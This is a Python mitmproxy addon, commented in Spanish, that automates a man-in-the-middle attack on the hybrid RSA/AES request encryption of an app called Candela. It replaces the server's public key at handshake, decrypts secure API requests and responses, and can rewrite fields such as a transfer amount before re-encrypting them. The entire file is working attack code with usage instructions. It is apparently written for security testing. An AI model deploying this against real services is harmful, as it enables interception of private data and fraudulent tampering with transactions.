"""
mitm_candela.py - Addon de mitmproxy que automatiza el ataque de SUSTITUCIÓN DE LLAVE PÚBLICA sobre el
cifrado híbrido x-key / x-iv de Candela App (y de cualquier app con el mismo patrón).

Qué hace:
  1. Intercepta GET /api/secure/handshake, guarda la llave pública REAL del servidor y la reemplaza por la nuestra.
     => El navegador cifra x-key con NUESTRA llave pública.
  2. En cada petición /api/secure/*: descifra x-key con nuestra llave privada, muestra el JSON en claro,
     aplica las modificaciones de TAMPER (opcional) y vuelve a cifrar con la llave REAL del servidor.
  3. Reemplaza x-client-pubkey por nuestra llave => el servidor cifra la respuesta hacia nosotros;
     la desciframos, la mostramos y la re-ciframos hacia la llave original del navegador (transparente).

Uso:
  pip install mitmproxy            (trae 'cryptography')
  mitmdump -s tools/hybrid/mitm_candela.py -p 8081 --set tamper='{"amount": 9000}' [--set tamper_path=/api/secure/transfer]
  Configura el navegador (o FoxyProxy) con proxy 127.0.0.1:8081 e instala el CA de mitmproxy (http://mitm.it).
  Burp: puedes encadenar Burp -> upstream mitmproxy, o usar la lógica de este archivo como referencia
        para tu extensión (ver tools/burp-extension/PROMPT_EXTENSION.md).
"""
import base64
import json
import os

from cryptography.hazmat.primitives import hashes, padding as sympad, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from mitmproxy import ctx, http

OAEP = padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None)


def aes_enc(key, iv, data: bytes) -> bytes:
    p = sympad.PKCS7(128).padder()
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return e.update(p.update(data) + p.finalize()) + e.finalize()


def aes_dec(key, iv, data: bytes) -> bytes:
    d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    u = sympad.PKCS7(128).unpadder()
    return u.update(d.update(data) + d.finalize()) + u.finalize()


class CandelaMitm:
    def __init__(self):
        self.attacker = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        self.attacker_pub_pem = self.attacker.public_key().public_bytes(
            serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo).decode()
        self.server_pub = None
        self.browser_pub = {}  # flow.id -> llave pública original del navegador

    def load(self, loader):
        loader.add_option("tamper", str, "", "JSON con campos a sobrescribir en las peticiones cifradas")
        loader.add_option("tamper_path", str, "/api/secure/transfer", "Solo se manipulan las peticiones a esta ruta")

    # 1) Sustitución de la llave pública en la respuesta del handshake
    def response(self, flow: http.HTTPFlow):
        path = flow.request.path.split("?")[0]
        if path == "/api/secure/handshake" and flow.response.status_code == 200:
            body = json.loads(flow.response.text)
            self.server_pub = serialization.load_pem_public_key(body["publicKey"].encode())
            body["publicKey"] = self.attacker_pub_pem
            flow.response.text = json.dumps(body)
            ctx.log.warn("[candela] publicKey del handshake reemplazada por la del atacante")
            return
        # 3) Respuesta cifrada hacia nuestra llave -> descifrar, mostrar y re-cifrar hacia el navegador
        if path.startswith("/api/secure/") and flow.id in self.browser_pub and flow.response.headers.get("x-key"):
            try:
                k = self.attacker.decrypt(base64.b64decode(flow.response.headers["x-key"]), OAEP)
                iv = base64.b64decode(flow.response.headers["x-iv"])
                data = json.loads(flow.response.text)["data"]
                plain = aes_dec(k, iv, base64.b64decode(data))
                ctx.log.warn(f"[candela] RESPONSE {path} en claro: {plain.decode(errors='replace')}")
                orig = serialization.load_pem_public_key(self.browser_pub.pop(flow.id))
                flow.response.headers["x-key"] = base64.b64encode(orig.encrypt(k, OAEP)).decode()
            except Exception as e:  # noqa
                ctx.log.error(f"[candela] no se pudo descifrar la respuesta: {e}")

    # 2) Peticiones cifradas: descifrar con nuestra llave, manipular y re-cifrar con la del servidor
    def request(self, flow: http.HTTPFlow):
        path = flow.request.path.split("?")[0]
        if not path.startswith("/api/secure/") or path.endswith("handshake") or self.server_pub is None:
            return
        q = flow.request.query
        xkey = flow.request.headers.get("x-key") or q.get("x-key")
        xiv = flow.request.headers.get("x-iv") or q.get("x-iv")
        data = q.get("data") if flow.request.method == "GET" else json.loads(flow.request.text or "{}").get("data")
        if not (xkey and xiv and data):
            return
        try:
            k = self.attacker.decrypt(base64.b64decode(xkey), OAEP)
        except Exception:
            ctx.log.info("[candela] x-key no está cifrada con nuestra llave (¿handshake previo?)")
            return
        iv = base64.b64decode(xiv)
        obj = json.loads(aes_dec(k, iv, base64.b64decode(data)))
        ctx.log.warn(f"[candela] REQUEST {flow.request.method} {path} en claro: {json.dumps(obj)}")
        if ctx.options.tamper and path == ctx.options.tamper_path:
            obj.update(json.loads(ctx.options.tamper))
            ctx.log.warn(f"[candela] REQUEST manipulada: {json.dumps(obj)}")
        new_data = base64.b64encode(aes_enc(k, iv, json.dumps(obj).encode())).decode()
        new_xkey = base64.b64encode(self.server_pub.encrypt(k, OAEP)).decode()
        if flow.request.method == "GET":
            q["data"], q["x-key"] = new_data, new_xkey
        else:
            flow.request.text = json.dumps({"data": new_data})
            flow.request.headers["x-key"] = new_xkey
        # Forzamos que la respuesta se cifre hacia nosotros
        cp = flow.request.headers.get("x-client-pubkey")
        if cp:
            self.browser_pub[flow.id] = base64.b64decode(cp)
            flow.request.headers["x-client-pubkey"] = base64.b64encode(self.attacker_pub_pem.encode()).decode()


addons = [CandelaMitm()]
